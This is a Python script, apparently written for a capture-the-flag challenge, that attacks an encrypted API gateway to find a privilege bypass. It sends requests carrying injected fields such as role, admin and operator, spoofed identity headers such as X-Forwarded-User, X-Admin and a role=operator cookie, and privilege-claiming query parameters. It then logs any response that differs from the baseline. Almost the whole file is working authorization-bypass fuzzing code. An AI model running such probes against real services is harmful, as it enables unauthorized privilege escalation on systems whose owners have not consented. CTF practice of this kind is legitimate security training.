#!/usr/bin/env python3
"""Gateway HTTP surface: envelope extra fields, HTTP headers, query params as privilege claims."""
import sys, json, os, base64, time, urllib.request, urllib.error
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def call_env(g, pt, env_extra=None, headers=None, query=None):
    g.seq += 1; seq=g.seq; iv=os.urandom(12)
    out=g.key.encrypt(iv,pt,g.aad(seq))
    env={"sid":g.sid,"seq":seq,"iv":gw.b64e(iv),"ct":gw.b64e(out[:-16]),"tag":gw.b64e(out[-16:])}
    if env_extra: env.update(env_extra)
    path = "/api/gateway" + (query or "")
    h={"content-type":"application/json","user-agent":gw.UA}
    if headers: h.update(headers)
    r=urllib.request.Request(gw.BASE+path, data=json.dumps(env).encode(), method="POST", headers=h)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: st=resp.status; b=resp.read()
    except urllib.error.HTTPError as e: return e.code, e.read()
    if st!=200: return st, b
    j=json.loads(b)
    if "error" in j: return st, json.dumps(j).encode()
    buf=base64.b64decode(j["ct"])+base64.b64decode(j["tag"])
    return st, g.key.decrypt(base64.b64decode(j["iv"]),buf,g.aad(j["seq"]))

def main():
    g=gw.Gateway(); g.boot()
    st,base=call_env(g,b'{"args":{},"op":"status"}')
    print("baseline", st, base[:150], flush=True)
    time.sleep(0.4)
    FIELDS=["channel","role","access","scope","level","typ","type","as","operator","admin","privileged",
            "elevated","user","identity","principal","actor","channel_id","access_level","claims",
            "session","ctx","mode","priv","permission","capabilities","group","groups","realm","tenant"]
    VALUES=["operator","oa","ops","oncall","admin",True]
    hits=0; n=0
    for f in FIELDS:
        for v in VALUES:
            try: st,r=call_env(g,b'{"args":{},"op":"status"}',{f:v})
            except Exception as e: print("EXC",f,v,repr(e)[:50],flush=True); time.sleep(1); continue
            n+=1
            if st!=200 or b'"channel":"ga"' not in r or b'"legacy_flag"' not in r:
                hits+=1; print("DIFF-ENV", f, v, "=>", st, r[:200], flush=True)
            time.sleep(0.42)
        if n%60<6: print("progress", n, "hits", hits, flush=True)
    # headers on gateway
    HDRS=[("X-Channel","oa"),("X-Channel","ops"),("X-Role","operator"),("X-Operator","1"),("X-Operator","true"),
          ("X-Access","operator"),("X-Access-Level","oa"),("X-Scope","operator"),("X-User","operator"),
          ("X-Forwarded-User","operator"),("X-Remote-User","operator"),("X-Auth-Request-User","operator"),
          ("X-Authenticated-User","operator"),("X-Service","blackbox-gw/1.4.2"),("X-Internal","1"),
          ("X-Transport","gw/v2"),("X-Session-Channel","oa"),("X-Privilege","operator"),("X-Admin","1"),
          ("Authorization","Bearer "+g.token),("Cookie","role=operator; channel=oa")]
    for hn,hv in HDRS:
        try: st,r=call_env(g,b'{"args":{},"op":"status"}',None,{hn:hv})
        except Exception as e: print("EXC-H",hn,repr(e)[:50],flush=True); time.sleep(1); continue
        n+=1
        if st!=200 or b'"channel":"ga"' not in r or b'"legacy_flag"' not in r:
            hits+=1; print("DIFF-HDR", hn, hv[:20], "=>", st, r[:200], flush=True)
        time.sleep(0.42)
    # query params
    for q in ["?channel=oa","?role=operator","?access=operator","?channel=ops&role=operator","?as=operator"]:
        try: st,r=call_env(g,b'{"args":{},"op":"status"}',None,None,q)
        except Exception as e: print("EXC-Q",q,repr(e)[:50],flush=True); time.sleep(1); continue
        n+=1
        if st!=200 or b'"channel":"ga"' not in r or b'"legacy_flag"' not in r:
            hits+=1; print("DIFF-Q", q, "=>", st, r[:200], flush=True)
        time.sleep(0.42)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
